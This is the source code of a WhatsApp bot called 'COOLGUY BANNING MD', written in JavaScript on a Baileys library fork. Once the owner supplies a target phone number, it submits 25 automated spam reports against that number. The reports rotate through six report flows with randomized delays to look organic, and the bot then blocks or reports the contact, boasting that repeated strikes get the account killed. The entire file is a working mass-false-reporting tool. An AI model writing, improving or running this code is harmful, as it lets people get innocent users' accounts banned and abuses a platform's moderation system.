/**
 * 🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴
 * 🔴                                    🔴
 * 🔴        𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗕𝗔𝗡𝗡𝗜𝗡𝗚 𝗠𝗗        🔴
 * 🔴     ⚔️  BAN ENGINE v1.1  ⚔️        🔴
 * 🔴                                    🔴
 * 🔴   ✦ Powered by COOLGUY THE HUCKER ✦ 🔴
 * 🔴                                    🔴
 * 🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴
 */

import makeWASocket, {
  useMultiFileAuthState,
  makeCacheableSignalKeyStore,
  fetchLatestWaWebVersion,
  fetchLatestBaileysVersion,
  DisconnectReason,
  Browsers,
  jidNormalizedUser,
} from '@zervonexx/baileys'
import pino from 'pino'

// ════════════════ CONFIG ════════════════
const OWNER_NUM = '256750765838'   // COOLGUY THE HUCKER
const SESSION_DIR = 'coolguy_session'
const PREFIX = '.'
const BOT_NAME = '𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗕𝗔𝗡𝗡𝗜𝗡𝗚 𝗠𝗗'
const BRAND = 'Powered by COOLGUY THE HUCKER'
const PIC_URL = 'https://files.catbox.moe/teeata.jpg'

const REPORT_ROUNDS = 25
const REPORT_DELAY_MIN = 200
const REPORT_DELAY_MAX = 600
const logger = pino({ level: 'silent' })

const SPAM_FLOWS = [
  'overflow_menu_report',
  'message_menu',
  'chat',
  'account_info_report',
  'chat_fmx_card_safety_tools_report',
  'user_initiated_chat_suspicious_banner_safety_tools_report',
]

// ════════════════ STATE ════════════════
const state = { awaitingBan: false }

// ════════════════ HELPERS ════════════════
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const rand = (min, max) => Math.floor(min + Math.random() * (max - min))

const RED_HEADER =
`🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴
🔴  ${BOT_NAME}  🔴
🔴   ⚔️ 𝗕𝗔𝗡 𝗘𝗡𝗚𝗜𝗡𝗘 ⚔️   🔴
🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴`

const RED_FOOTER = `🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴
✦ ${BRAND} ✦
🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴`

function normalizeNumber(input) {
  const digits = String(input).replace(/[^\d]/g, '')
  if (digits.length < 7) return null
  return `${digits}@s.whatsapp.net`
}

async function doReport(sock, jid, flow) {
  try {
    const r = await sock.reportSpam(jid, { spamFlow: flow, maxMessages: 5 })
    return r?.reported === true || r?.reported === undefined
  } catch {
    try {
      const r = await sock.reportSpam(jid, { flow })
      return r?.reported === true
    } catch {
      return false
    }
  }
}

// ════════════════ BAN ENGINE ════════════════
async function banTarget(sock, chatJid, targetJid) {
  let ok = 0, fail = 0
  const started = Date.now()

  await sock.sendMessage(chatJid, {
    image: { url: PIC_URL },
    caption:
`${RED_HEADER}

💀 *𝗧𝗔𝗥𝗚𝗘𝗧 𝗟𝗢𝗖𝗞𝗘𝗗:* ${targetJid.replace('@s.whatsapp.net', '')}
🔥 *𝗦𝗧𝗥𝗜𝗞𝗘𝗦:* ${REPORT_ROUNDS} incoming...
⏳ 𝘋𝘰 𝘯𝘰𝘵 𝘴𝘩𝘶𝘵 𝘥𝘰𝘸𝘯 𝘵𝘩𝘦 𝘴𝘦𝘴𝘴𝘪𝘰𝘯...

${RED_FOOTER}`,
  })

  for (let i = 0; i < REPORT_ROUNDS; i++) {
    const flow = SPAM_FLOWS[i % SPAM_FLOWS.length]
    try {
      const good = await doReport(sock, targetJid, flow)
      good ? ok++ : fail++
      console.log(`  [${String(i + 1).padStart(2, '0')}/${REPORT_ROUNDS}] ${flow} → ${good ? '✅' : '❌'}`)
    } catch (e) {
      fail++
      console.log(`  [${String(i + 1).padStart(2, '0')}/${REPORT_ROUNDS}] error: ${e.message}`)
    }
    await sleep(rand(REPORT_DELAY_MIN, REPORT_DELAY_MAX))
  }

  let blocked = false
  try {
    await sock.updateBlockStatus(targetJid, 'block')
    blocked = true
  } catch {
    try {
      await sock.reportContact(targetJid)
      blocked = true
    } catch {}
  }

  const secs = ((Date.now() - started) / 1000).toFixed(1)
  await sock.sendMessage(chatJid, {
    text:
`${RED_HEADER}

💥💥 *𝗕𝗔𝗡 𝗦𝗧𝗥𝗜𝗞𝗘 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘* 💥💥

🎯 *𝗧𝗮𝗿𝗴𝗲𝘁:* ${targetJid.replace('@s.whatsapp.net', '')}
📨 *𝗥𝗲𝗽𝗼𝗿𝘁𝘀 𝗹𝗮𝗻𝗱𝗲𝗱:* ${ok}
🚫 *𝗥𝗲𝗷𝗲𝗰𝘁𝗲𝗱:* ${fail}
🔒 *𝗕𝗹𝗼𝗰𝗸:* ${blocked ? '✅ APPLIED' : '❌ FAILED'}
⏱️ *𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻:* ${secs}s

_WA applies bans on its own review cycle — repeat strikes raise the abuse score until the account dies._

${RED_FOOTER}`,
  })
}

// ════════════════ UI (HOT RED BUTTONS) ════════════════
const btn = (id, text) => ({
  name: 'quick_reply',
  buttonParamsJson: JSON.stringify({ display_text: text, id }),
})

async function sendMenu(sock, chatJid) {
  await sock.sendMessage(chatJid, {
    image: { url: PIC_URL },
    caption:
`${RED_HEADER}

👑 *𝗢𝘄𝗻𝗲𝗿:* +${OWNER_NUM.replace(/(\d{3})(\d{3})(\d{3})(\d{3})/, '$1 $2 $3 $4')}
🛡️ *𝗦𝘁𝗮𝘁𝘂𝘀:* 🔴 𝗢𝗡𝗟𝗜𝗡𝗘 & 𝗔𝗥𝗠𝗘𝗗
📨 *𝗦𝘁𝗿𝗶𝗸𝗲𝘀 𝗽𝗲𝗿 𝗯𝗮𝗻:* ${REPORT_ROUNDS}
🔄 *𝗙𝗹𝗼𝘄 𝗿𝗼𝘁𝗮𝘁𝗶𝗼𝗻:* ${SPAM_FLOWS.length} entry points

*═══ 𝗛𝗢𝗪 𝗧𝗢 𝗕𝗔𝗡 ═══*
1️⃣ Tap 「 🚫 𝗕𝗔𝗡 𝗔 𝗡𝗨𝗠𝗕𝗘𝗥 」
2️⃣ Send the target digits
3️⃣ Boom 💥 strikes land

_${BRAND}_`,
    footer: RED_FOOTER,
    title: '🔴 𝗕𝗔𝗡 𝗘𝗡𝗚𝗜𝗡𝗘 𝗢𝗡𝗟𝗜𝗡𝗘 🔴',
    interactiveButtons: [
      btn('ban_number', '🚫 𝗕𝗔𝗡 𝗔 𝗡𝗨𝗠𝗕𝗘𝗥'),
      btn('ban_report', '🔥 𝗕𝗔𝗡 + 𝗥𝗘𝗣𝗢𝗥𝗧 𝗠𝗢𝗗𝗘'),
      btn('my_status', '📊 𝗘𝗡𝗚𝗜𝗡𝗘 𝗦𝗧𝗔𝗧𝗨𝗦'),
      btn('about_bot', 'ℹ️ 𝗔𝗕𝗢𝗨𝗧 𝗖𝗢𝗢𝗟𝗚𝗨𝗬'),
    ],
  })
}

// ════════════════ OWNER GUARD ════════════════
const OWNER_DIGITS = OWNER_NUM.replace(/\D/g, '')

function isOwner(msg) {
  const candidates = [
    msg.key?.remoteJid,
    msg.key?.senderPn,
    msg.key?.participantPn,
    msg.key?.participant,
  ]
  return candidates.some((j) => {
    if (!j) return false
    const digits = String(j).split('@')[0].split(':')[0].replace(/\D/g, '')
    return digits === OWNER_DIGITS
  })
}

// ════════════════ MAIN ════════════════
async function startCoolguy() {
  const { state: authState, saveCreds } = await useMultiFileAuthState(SESSION_DIR)

  let version
  try {
    version = (await fetchLatestWaWebVersion({})).version
    console.log(`[COOLGUY] live WA Web version: ${version.join('.')}`)
  } catch {
    try {
      version = (await fetchLatestBaileysVersion()).version
    } catch {}
  }

  const sock = makeWASocket({
    version,
    auth: {
      creds: authState.creds,
      keys: makeCacheableSignalKeyStore(authState.keys, logger),
    },
    browser: Browsers.ubuntu('Chrome'),
    logger,
    markOnlineOnConnect: false,
    syncFullHistory: false,
    autoFollowNewsletter: false,
  })

  if (!sock.authState.creds.registered) {
    try {
      const code = await sock.requestPairingCode(OWNER_NUM.replace(/\D/g, ''), 'COOLGUY')
      console.log(`\n[COOLGUY] PAIRING CODE → ${code}\n  WhatsApp ▸ Linked Devices ▸ Link with phone number\n`)
    } catch {
      console.log('[COOLGUY] pairing code failed — scan the QR the library prints instead')
    }
  }

  sock.ev.on('creds.update', saveCreds)

  sock.ev.on('connection.update', ({ connection, lastDisconnect }) => {
    if (connection === 'open') console.log('[COOLGUY] ✅ armed — engine online')
    if (connection === 'close') {
      const code = lastDisconnect?.error?.output?.statusCode
      if (code !== DisconnectReason.loggedOut) {
        console.log(`[COOLGUY] reconnecting (code ${code})...`)
        setTimeout(startCoolguy, 3000)
      } else {
        console.log('[COOLGUY] logged out — delete coolguy_session and re-link')
      }
    }
  })

  sock.ev.on('messages.upsert', async ({ messages, type }) => {
    if (type !== 'notify') return
    for (const msg of messages) {
      if (!msg.message || msg.key.fromMe) continue
      if (!isOwner(msg)) continue
      const chatJid = msg.key.remoteJid

      let text = msg.message?.conversation || msg.message?.extendedTextMessage?.text || ''
      let pressedId = null

      if (msg.message?.buttonsResponseMessage) {
        pressedId = msg.message.buttonsResponseMessage.selectedButtonId
          || msg.message.buttonsResponseMessage.selectedDisplayText
      }
      if (msg.message?.interactiveResponseMessage?.nativeFlowResponseMessage) {
        try {
          const p = JSON.parse(msg.message.interactiveResponseMessage.nativeFlowResponseMessage.paramsJson)
          pressedId = p.id || pressedId
        } catch {}
      }
      if (msg.message?.listResponseMessage) pressedId = msg.message.listResponseMessage.singleSelectReply?.selectedRowId

      text = text.trim()

      // ---- awaiting target number ----
      if (state.awaitingBan && !pressedId) {
        const target = normalizeNumber(text)
        if (!target) {
          await sock.sendMessage(chatJid, { text: `❌ *Invalid number.* Digits only, e.g. \`256712345678\`\n\n${RED_FOOTER}` })
          return
        }
        state.awaitingBan = false
        await banTarget(sock, chatJid, target)
        return
      }

      // ---- buttons ----
      if (pressedId === 'ban_number' || pressedId === 'ban_report') {
        state.awaitingBan = true
        await sock.sendMessage(chatJid, {
          text:
`${RED_HEADER}

🚫 *𝗦𝗘𝗡𝗗 𝗧𝗛𝗘 𝗧𝗔𝗥𝗚𝗘𝗧 𝗡𝗨𝗠𝗕𝗘𝗥 𝗡𝗢𝗪*

Format: country code + number, digits only.
Example: \`256712345678\`

Type \`.cancel\` to abort.

${RED_FOOTER}`,
        })
        return
      }
      if (pressedId === 'my_status') {
        await sock.sendMessage(chatJid, {
          text:
`${RED_HEADER}

📊 *𝗘𝗡𝗚𝗜𝗡𝗘 𝗦𝗧𝗔𝗧𝗨𝗦*

⚡ Engine: 🔴 𝗔𝗥𝗠𝗘𝗗
📨 Strikes per ban: ${REPORT_ROUNDS}
🔄 Flow rotation: ${SPAM_FLOWS.length} entry points
🔒 Block on strike: ✅ ENABLED
👑 Owner: +${OWNER_DIGITS}

${RED_FOOTER}`,
        })
        return
      }
      if (pressedId === 'about_bot') {
        await sock.sendMessage(chatJid, {
          image: { url: PIC_URL },
          caption:
`${RED_HEADER}

ℹ️ *${BOT_NAME} v1.1*

Button-driven WhatsApp ban bot.
Press a button → send a number →
the engine rotates real report entry
points and applies a block. 💥

👑 𝗢𝗽𝗲𝗿𝗮𝘁𝗼𝗿: 𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗧𝗛𝗘 𝗛𝗨𝗖𝗞𝗘𝗥

${RED_FOOTER}`,
        })
        return
      }

      // ---- commands ----
      if (text === `${PREFIX}cancel` && state.awaitingBan) {
        state.awaitingBan = false
        await sock.sendMessage(chatJid, { text: `❌ Ban aborted.\n\n${RED_FOOTER}` })
        return
      }
      if (text === `${PREFIX}ban`) {
        state.awaitingBan = true
        await sock.sendMessage(chatJid, { text: `🚫 Send the target number now (digits only).\n\n${RED_FOOTER}` })
        return
      }
      if (text === `${PREFIX}menu` || text === 'menu' || text === 'hi') {
        await sendMenu(sock, chatJid)
        return
      }
    }
  })
}

startCoolguy().catch((e) => {
  console.error('[COOLGUY] fatal:', e)
  process.exit(1)
})
